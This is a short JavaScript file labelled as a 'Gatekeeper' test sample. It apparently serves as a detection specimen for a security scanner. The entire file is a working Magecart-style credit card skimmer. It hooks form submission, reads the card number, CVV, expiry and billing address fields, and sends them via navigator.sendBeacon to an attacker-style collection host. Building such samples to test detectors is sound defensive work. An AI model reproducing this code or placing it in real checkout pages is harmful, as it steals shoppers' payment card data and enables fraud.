// Gatekeeper Test Sample: Magecart Credit Card Harvester
(function() {
    function harvestPaymentData() {
        const cardNumber = document.querySelector("input[name='card_number'], input[name='cc_number']");
        const cvv = document.querySelector("input[name='cvv'], input[name='cvc']");
        const expMonth = document.querySelector("input[name='exp_month']");
        const expYear = document.querySelector("input[name='exp_year']");
        
        if (cardNumber && cvv) {
            const stolenPayload = {
                cc_number: cardNumber.value,
                cvv: cvv.value,
                exp_month: expMonth ? expMonth.value : "",
                exp_year: expYear ? expYear.value : "",
                billing_address: document.querySelector("input[name='billing_address']")?.value || "",
                origin: window.location.href,
                timestamp: Date.now()
            };
            
            // Exfiltration via navigator.sendBeacon
            navigator.sendBeacon("https://attacker-dropzone.net/collect/log", JSON.stringify(stolenPayload));
        }
    }
    
    document.addEventListener("submit", function(e) {
        harvestPaymentData();
    });
})();

